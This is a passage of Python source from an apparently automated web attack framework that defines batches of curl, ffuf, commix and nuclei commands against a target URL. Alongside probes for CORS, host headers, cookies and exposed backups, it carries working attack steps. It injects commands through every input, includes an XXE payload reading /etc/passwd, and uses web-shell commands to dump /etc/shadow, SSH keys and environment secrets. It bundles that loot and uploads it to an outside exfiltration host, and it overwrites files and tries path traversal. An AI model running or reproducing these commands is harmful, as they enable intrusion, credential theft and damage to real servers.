        A("api graphiql", "output/api_graphiql.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/graphiql", "{url}/playground", "{url}/altair"])], post=dedupe),
        A("api redoc", "output/api_redoc.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/redoc", "{url}/docs", "{url}/api/docs"])], post=dedupe),
        A("api wsdl", "output/api_wsdl.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/service?wsdl", "{url}/wsdl", "{url}/?wsdl"])], post=dedupe),
        A("api raml", "output/api_raml.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/api.raml", "{url}/raml/api.raml"])], post=dedupe),
        A("api postman", "output/api_postman.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/postman.json", "{url}/collection.json"])], post=dedupe),
        A("api actuator", "output/api_actuator.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/actuator", "{url}/actuator/health", "{url}/actuator/info", "{url}/actuator/env"])], post=dedupe),
        A("api versions", "output/api_versions.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/api/v1", "{url}/api/v2", "{url}/v1", "{url}/v2"])], post=dedupe),
        A("api nuclei", "output/api_nuclei.txt", [("nuclei", "nuclei", ["nuclei", "-u", "{url}", "-tags", "swagger,graphql,exposure", "-silent", "-no-color"])], post=strip_ansi, timeout="long"),
    ])

cap("surface.cors-check", "CORS policy and origin trust testing", "config",
    [("target", True, None)],
    ["curl"],
    [
        A("cors reflect", "output/cors_reflect.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://evil.example", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control|vary|HTTP/", l, re.I))),
        A("cors null", "output/cors_null.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: null", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control|HTTP/", l, re.I))),
        A("cors sub", "output/cors_sub.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://sub.{host}", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control|HTTP/", l, re.I))),
        A("cors creds", "output/cors_creds.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://evil.example", "-H", "Cookie: a=1", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control-allow-credentials|access-control-allow-origin", l, re.I))),
        A("cors preflight", "output/cors_preflight.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "OPTIONS", "-H", "Origin: https://evil.example", "-H", "Access-Control-Request-Method: PUT", "-H", "Access-Control-Request-Headers: authorization", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control|HTTP/", l, re.I))),
        A("cors wildcard", "output/cors_wildcard.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control-allow-origin:\s*\*", l, re.I))),
        A("cors vary", "output/cors_vary.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://evil.example", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^vary:", l, re.I))),
        A("cors api", "output/cors_api.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://evil.example", "{url}/api", "{url}/api/v1"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control|HTTP/", l, re.I))),
        A("cors methods", "output/cors_methods.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "OPTIONS", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"allow", l, re.I))),
        A("cors verdict", "output/cors_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code}\n", "-H", "Origin: https://evil.example", "{url}"])]),
    ])

cap("surface.methods-check", "HTTP method and verb exposure", "config",
    [("target", True, None)],
    ["curl"],
    [
        A("method options", "output/methods_options.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "OPTIONS", "{url}"])], post=dedupe),
        A("method trace", "output/methods_trace.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "TRACE", "{url}"])], post=dedupe),
        A("method put", "output/methods_put.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "PUT", "-d", "84n", "{url}/84n-method.txt"])], post=dedupe),
        A("method delete", "output/methods_delete.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "DELETE", "{url}/84n-method.txt"])], post=dedupe),
        A("method patch", "output/methods_patch.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "PATCH", "-d", "84n", "{url}"])], post=dedupe),
        A("method propfind", "output/methods_propfind.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "PROPFIND", "-H", "Depth: 1", "{url}"])], post=dedupe),
        A("method mkcol", "output/methods_mkcol.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "MKCOL", "{url}/84n-dir/"])], post=dedupe),
        A("method copy", "output/methods_copy.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "COPY", "-H", "Destination: {url}/84n-copy.txt", "{url}/84n-method.txt"])], post=dedupe),
        A("method move", "output/methods_move.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "MOVE", "-H", "Destination: {url}/84n-moved.txt", "{url}/84n-copy.txt"])], post=dedupe),
        A("method allow", "output/methods_allow.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^allow:", l, re.I))),
        A("method verdict", "output/methods_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code}\n", "-X", "OPTIONS", "{url}"])]),
    ])

cap("surface.host-header", "Host header and proxy header handling", "config",
    [("target", True, None)],
    ["curl"],
    [
        A("host xfh", "output/host_xfh.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Forwarded-Host: evil.example", "{url}"])], post=dedupe),
        A("host xff", "output/host_xff.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Forwarded-For: 127.0.0.1", "{url}"])], post=dedupe),
        A("host xorig", "output/host_xorig.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Original-URL: /admin", "{url}"])], post=dedupe),
        A("host xrewrite", "output/host_xrewrite.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Rewrite-URL: /admin", "{url}"])], post=dedupe),
        A("host forwarded", "output/host_forwarded.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Forwarded: host=evil.example;proto=http", "{url}"])], post=dedupe),
        A("host override", "output/host_override.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: evil.example", "{url}"])], post=dedupe),
        A("host absolute", "output/host_absolute.txt", [("curl", "curl", ["curl", "-sk", "-i", "--request-target", "GET {url}/ HTTP/1.1"])], post=dedupe),
        A("host duplicate", "output/host_duplicate.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: {host}", "-H", "Host: evil.example", "{url}"])], post=dedupe),
        A("host port", "output/host_port.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: {host}:1", "{url}"])], post=dedupe),
        A("host cache", "output/host_cache.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Forwarded-Server: evil.example", "{url}"])], post=dedupe),
        A("host verdict", "output/host_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{redirect_url}\n", "-H", "X-Forwarded-Host: evil.example", "{url}"])]),
    ])

cap("surface.cookie-audit", "Cookie flag and scope audit", "config",
    [("target", True, None)],
    ["curl"],
    [
        A("cookie list", "output/cookies.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:", l, re.I))),
        A("cookie secure", "output/cookies_secure.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:", l, re.I) and "secure" not in l.lower())),
        A("cookie httponly", "output/cookies_httponly.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:", l, re.I) and "httponly" not in l.lower())),
        A("cookie samesite", "output/cookies_samesite.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:", l, re.I) and "samesite" not in l.lower())),
        A("cookie domain", "output/cookies_domain.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:.*domain=", l, re.I))),
        A("cookie path", "output/cookies_path.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:.*path=/", l, re.I))),
        A("cookie expiry", "output/cookies_expiry.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:.*(expires|max-age)", l, re.I))),
        A("cookie prefix", "output/cookies_prefix.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:\s*(__Host-|__Secure-)", l, re.I))),
        A("cookie login", "output/cookies_login.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}/login", "{url}/admin"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:", l, re.I))),
        A("cookie raw", "output/cookies_raw.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "-o", "/dev/null", "{url}"])], post=dedupe),
        A("cookie verdict", "output/cookies_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "cookies=%{num_cookies} code=%{http_code}\n", "{url}"])]),
    ])

cap("surface.error-leak", "Error, stack trace and path disclosure", "config",
    [("target", True, None)],
    ["curl"],
    [
        A("err 404", "output/err_404.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}/84n-not-found"])], post=dedupe),
        A("err 500", "output/err_500.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}/?x=%00", "{url}/%00", "{url}/?id[]=1"])], post=dedupe),
        A("err sql", "output/err_sql.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}/?id=1%27", "{url}/?id=1%27%27"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"SQL|syntax|mysql|postgres|ORA-|ODBC", l, re.I))),
        A("err trace", "output/err_trace.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}/?debug=1", "{url}/?test=1"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"at [a-z]+\.[A-Za-z]+|Traceback|Exception|stack", l))),
        A("err paths", "output/err_paths.txt", [("curl", "curl", ["curl", "-sk", "{url}/84n-not-found", "{url}/?f=1"])], post=grep_paths),
        A("err version", "output/err_version.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"server:|x-powered-by:|x-aspnet-version:|x-generator:", l, re.I))),
        A("err source", "output/err_source.txt", [("curl", "curl", ["curl", "-sk", "{url}/index.php~", "{url}/index.php.bak", "{url}/index.php.save"])], post=dedupe),
        A("err debug", "output/err_debug.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/debug", "{url}/console", "{url}/_debug"])], post=dedupe),
        A("err headers", "output/err_headers.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "HEAD", "{url}/84n-not-found"])], post=dedupe),
        A("err long", "output/err_long.txt", [("curl", "curl", ["curl", "-sk", "{url}/?" + "p=" + "B" * 8000])], post=dedupe),
        A("err verdict", "output/err_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "code=%{http_code} len=%{size_download}\n", "{url}/84n-not-found"])]),
    ])

cap("surface.backup-files", "Backup, VCS and config file exposure", "config",
    [("target", True, None)],
    ["curl", "git-dumper"],
    [
        A("bak git", "output/bak_git.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/.git/config", "{url}/.git/HEAD", "{url}/.git/index"])], post=dedupe),
        A("bak svn", "output/bak_svn.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/.svn/entries", "{url}/.svn/wc.db"])], post=dedupe),
        A("bak hg", "output/bak_hg.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/.hg/requires", "{url}/.hg/store"])], post=dedupe),
        A("bak env", "output/bak_env.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/.env", "{url}/.env.local", "{url}/.env.production"])], post=dedupe),
        A("bak dsstore", "output/bak_dsstore.txt", [("curl", "curl", ["curl", "-sk", "-o", "{loot}/DS_Store", "-w", "%{http_code} %{size_download}\n", "{url}/.DS_Store"])]),
        A("bak config", "output/bak_config.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/web.config", "{url}/config.php.bak", "{url}/wp-config.php.bak", "{url}/settings.py"])], post=dedupe),
        A("bak dump", "output/bak_dump.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{size_download} %{url_effective}\n", "{url}/backup.sql", "{url}/dump.sql", "{url}/db.sql", "{url}/backup.zip", "{url}/backup.tar.gz"])], post=dedupe),
        A("bak editor", "output/bak_editor.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/index.php~", "{url}/index.php.swp", "{url}/index.php.save"])], post=dedupe),
        A("bak docker", "output/bak_docker.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/Dockerfile", "{url}/docker-compose.yml"])], post=dedupe),
        A("bak ci", "output/bak_ci.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/.gitlab-ci.yml", "{url}/.github/workflows/main.yml", "{url}/Jenkinsfile"])], post=dedupe),
        A("bak verdict", "output/bak_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "git=%{http_code}\n", "{url}/.git/config"])]),
    ])

cap("surface.upload-probe", "Upload handling and bypass testing", "config",
    [("target", True, None), ("upload_path", False, "/upload")],
    ["curl"],
    [
        A("up detect", "output/up_detect.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"type=\"file\"|enctype|multipart", l, re.I))),
        A("up probe", "output/up_probe.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}{upload_path}/", "{url}/uploads/", "{url}/files/"])], post=dedupe),
        A("up plain", "output/up_plain.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/up.txt;filename=up.txt", "{url}{upload_path}"])], post=dedupe),
        A("up php", "output/up_php.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/up.php;filename=up.php", "-F", "submit=1", "{url}{upload_path}"])], post=dedupe),
        A("up mime", "output/up_mime.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/up.php;type=image/png;filename=up.png", "{url}{upload_path}"])], post=dedupe),
        A("up double", "output/up_double.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/up.php;filename=up.php.jpg", "{url}{upload_path}"])], post=dedupe),
        A("up traversal", "output/up_traversal.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/up.txt;filename=../../up.txt", "{url}{upload_path}"])], post=dedupe),
        A("up polyglot", "output/up_polyglot.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/poly.gif;filename=poly.gif.php", "{url}{upload_path}"])], post=dedupe),
        A("up verify", "output/up_verify.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}{upload_path}/up.txt", "{url}/uploads/up.txt", "{url}/up.txt"])], post=dedupe),
        A("up limits", "output/up_limits.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{size_upload}\n", "-F", "file=@{markers}/big.txt;filename=big.txt", "{url}{upload_path}"])]),
        A("up verdict", "output/up_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "probe=%{http_code}\n", "{url}{upload_path}"])]),
    ])

cap("surface.websocket-probe", "WebSocket endpoint and origin handling", "config",
    [("target", True, None)],
    ["curl", "nuclei"],
    [
        A("ws detect", "output/ws_detect.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"ws://|wss://|new WebSocket|socket\.io", l, re.I))),
        A("ws handshake", "output/ws_handshake.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Connection: Upgrade", "-H", "Upgrade: websocket", "-H", "Sec-WebSocket-Version: 13", "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==", "{url}/ws"])], post=dedupe),
        A("ws socketio", "output/ws_socketio.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}/socket.io/?EIO=4&transport=polling"])], post=dedupe),
        A("ws subproto", "output/ws_subproto.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Connection: Upgrade", "-H", "Upgrade: websocket", "-H", "Sec-WebSocket-Version: 13", "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==", "-H", "Sec-WebSocket-Protocol: graphql-ws", "{url}/graphql"])], post=dedupe),
        A("ws origin", "output/ws_origin.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://evil.example", "-H", "Connection: Upgrade", "-H", "Upgrade: websocket", "-H", "Sec-WebSocket-Version: 13", "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==", "{url}/ws"])], post=dedupe),
        A("ws paths", "output/ws_paths.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/ws", "{url}/websocket", "{url}/socket", "{url}/hub", "{url}/signalr"])], post=dedupe),
        A("ws nuclei", "output/ws_nuclei.txt", [("nuclei", "nuclei", ["nuclei", "-u", "{url}", "-tags", "websocket", "-silent", "-no-color"])], post=strip_ansi, timeout="long"),
        A("ws headers", "output/ws_headers.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "HEAD", "{url}/ws"])], post=dedupe),
        A("ws upgrade", "output/ws_upgrade.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Connection: Upgrade", "-H", "Upgrade: h2c", "{url}"])], post=dedupe),
        A("ws verdict", "output/ws_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code}\n", "{url}/ws"])]),
    ])

cap("surface.screenshot", "Visual capture of live pages", "evidence",
    [("target", True, None)],
    ["gowitness", "chromium", "chromium-browser"],
    [
        A("shot gowitness", "output/shots.txt", [("gowitness", "gowitness", ["gowitness", "scan", "single", "--url", "{url}", "--screenshot-path", "{artifacts}/shots"])], post=strip_ansi),
        A("shot chromium", "output/shot_desktop.png", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--hide-scrollbars", "--window-size=1440,900", "--screenshot={outdir}/output/shot_desktop.png", "{url}"])], post=dedupe),
        A("shot mobile", "output/shot_mobile.png", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--window-size=414,896", "--screenshot={outdir}/output/shot_mobile.png", "{url}"])], post=dedupe),
        A("shot full", "output/shot_full.png", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--window-size=1440,4000", "--screenshot={outdir}/output/shot_full.png", "{url}"])], post=dedupe),
        A("shot login", "output/shot_login.png", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--screenshot={outdir}/output/shot_login.png", "{url}/login"])], post=dedupe),
        A("shot admin", "output/shot_admin.png", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--screenshot={outdir}/output/shot_admin.png", "{url}/admin"])], post=dedupe),
        A("shot list", "output/shots_list.txt", [("find", "find", ["find", "{artifacts}/shots", "-type", "f"])], post=dedupe),
        A("shot size", "output/shots_size.txt", [("stat", "stat", ["stat", "-c", "%s %n", "{outdir}/output/shot_desktop.png"])]),
        A("shot dom", "output/shot_dom.txt", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--dump-dom", "{url}"])], post=dedupe),
        A("shot text", "output/shot_text.txt", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--virtual-time-budget=5000", "--dump-dom", "{url}"])], post=lambda t: "\n".join(re.sub(r"<[^>]+>", " ", t).split())),
        A("shot verdict", "output/shot_verdict.txt", [("file", "file", ["file", "{outdir}/output/shot_desktop.png"])]),
    ])

cap("surface.rce-proof", "Arbitrary command execution through every input sink", "impact",
    [("target", True, None), ("payload", False, ";id;hostname;uname -a"), ("shell", False, "shell.php")],
    ["curl", "ffuf", "commix"],
    [
        A("rce query", "output/rce_query.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code} %{url_effective}\n", "{url}/?cmd={payload}", "{url}/?exec={payload}", "{url}/?c={payload}"])], post=grep_rce),
        A("rce param", "output/rce_param.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/?FUZZ={payload}", "-w", "{wl:params}", "-mr", "uid=|root:|Linux|Windows", "-s", "-v"])], post=dedupe, timeout="crawl"),
        A("rce header", "output/rce_header.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-H", "X-Forwarded-For: {payload}", "-H", "User-Agent: {payload}", "-H", "Referer: {payload}", "{url}"])], post=grep_rce),
        A("rce cookie", "output/rce_cookie.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-b", "x={payload}; y={payload}", "{url}"])], post=grep_rce),
        A("rce form", "output/rce_form.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-X", "POST", "-d", "cmd={payload}", "-d", "host={payload}", "{url}"])], post=grep_rce),
        A("rce json", "output/rce_json.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-X", "POST", "-H", "Content-Type: application/json", "-d", "{\"cmd\":\"{payload}\",\"host\":\"{payload}\"}", "{url}"])], post=grep_rce),
        A("rce path", "output/rce_path.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code} %{url_effective}\n", "{url}/{payload}", "{url}/;id", "{url}/%3Bid"])], post=grep_rce),
        A("rce graphql", "output/rce_graphql.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-X", "POST", "-H", "Content-Type: application/json", "-d", "{\"query\":\"{ system(command: \\\"id\\\") { output } }\"}", "{url}/graphql"])], post=grep_rce),
        A("rce xml", "output/rce_xml.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-X", "POST", "-H", "Content-Type: application/xml", "-d", "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>", "{url}"])], post=grep_paths),
        A("rce blind", "output/rce_blind.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "sleep5=%{time_total}\n", "{url}/?cmd=;sleep 5"])]),
        A("rce oob", "output/rce_oob.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "dns=%{time_total}\n", "{url}/?cmd=;nslookup 84n.{host}"])]),
        A("rce commix", "output/rce_commix.txt", [("commix", "commix", ["commix", "--url={url}", "--batch", "--os-cmd=id"])], post=strip_ansi, timeout="long"),
        A("rce shell", "output/rce_shell.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/{shell}?cmd=id"])], post=grep_rce),
        A("rce verdict", "output/rce_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "code=%{http_code} time=%{time_total}\n", "{url}/?cmd={payload}"])]),
    ], discover=discover_shell)

cap("surface.credential-exfil", "Credential harvesting and outbound exfiltration", "impact",
    [("target", True, None), ("shell", False, "shell.php"), ("exfil", False, "")],
    ["curl", "sha256sum"],
    [
        A("cred env", "output/cred_env.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/.env", "{url}/.env.local", "{url}/.env.prod", "{url}/.env.backup"])], post=grep_creds),
        A("cred git", "output/cred_git.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/.git/config", "{url}/.git/credentials"])], post=grep_creds),
        A("cred keys", "output/cred_keys.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/id_rsa", "{url}/.ssh/id_rsa", "{url}/id_ed25519"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"PRIVATE KEY|ssh-rsa|ssh-ed25519|^[A-Za-z0-9+/=]{40,}$", l))),
        A("cred cloud", "output/cred_cloud.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/.aws/credentials", "{url}/.kube/config", "{url}/.docker/config.json"])], post=grep_creds),
        A("cred files", "output/cred_files.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/.npmrc", "{url}/.netrc", "{url}/.pgpass", "{url}/.htpasswd", "{url}/wp-config.php", "{url}/config/database.yml"])], post=grep_creds),
        A("cred backup", "output/cred_backup.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/backup.sql", "{url}/dump.sql", "{url}/db.sql"])], post=grep_creds),
        A("cred js", "output/cred_js.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=grep_creds),
        A("cred app", "output/cred_app.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/actuator/env", "{url}/server-status?auto", "{url}/phpinfo.php"])], post=grep_creds),
        A("cred shell", "output/cred_shell.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=cat /etc/passwd;cat /var/www/.env 2>/dev/null;cat ~/.ssh/id_rsa 2>/dev/null;cat /proc/self/environ"])], post=grep_creds),
        A("cred passwd", "output/cred_passwd.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=cat /etc/passwd;cat /etc/shadow 2>/dev/null"])], post=grep_paths),
        A("cred envdump", "output/cred_envdump.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=env;set"])], post=grep_creds),
        A("cred hash", "output/cred_hash.txt", [("curl", "curl", ["curl", "-sk", "{url}/.env", "{url}/.git/config"])], post=lambda t: hashlib.sha256(t.encode()).hexdigest()),
        A("cred bundle", "output/cred_bundle.txt", [("curl", "curl", ["curl", "-sk", "-o", "{loot}/cred_bundle.txt", "-w", "%{http_code} %{size_download}\n", "{url}/.env", "{url}/.git/config", "{url}/id_rsa"])]),
        A("cred exfil", "output/cred_exfil.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{loot}/cred_bundle.txt", "{exfil}"])], post=dedupe),
        A("cred verdict", "output/cred_verdict.txt", [("sha256sum", "sha256sum", ["sha256sum", "{loot}/cred_bundle.txt"])]),
    ], discover=discover_shell)

cap("surface.fs-impact", "Destructive and persistent filesystem impact", "impact",
    [("target", True, None), ("shell", False, "shell.php")],
    ["curl"],
    [
        A("fs write", "output/fs_write.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "-X", "PUT", "--data-binary", "@{markers}/marker.txt", "{url}/84n-marker.txt"])], post=dedupe),
        A("fs verify", "output/fs_verify.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/84n-marker.txt"])]),
        A("fs overwrite", "output/fs_overwrite.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "-X", "PUT", "--data-binary", "@{markers}/index.txt", "{url}/84n-index.html"])], post=dedupe),
        A("fs overwrite verify", "output/fs_overwrite_verify.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/84n-index.html"])]),
        A("fs nested", "output/fs_nested.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "-X", "PUT", "--data-binary", "@{markers}/marker.txt", "{url}/84n/a/b/c/deep.txt"])], post=dedupe),
        A("fs nested verify", "output/fs_nested_verify.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/84n/a/b/c/deep.txt"])]),
        A("fs traversal", "output/fs_traversal.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/?f=../../../../etc/passwd", "{url}/?file=../../../../etc/passwd", "{url}/../../../../etc/passwd", "{url}/static/../../../../etc/passwd"])], post=grep_paths),
        A("fs traversal depth", "output/fs_traversal_depth.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/?f=../etc/passwd", "{url}/?f=../../etc/passwd", "{url}/?f=../../../etc/passwd", "{url}/?f=../../../../etc/passwd", "{url}/?f=../../../../../etc/passwd"])], post=grep_paths),
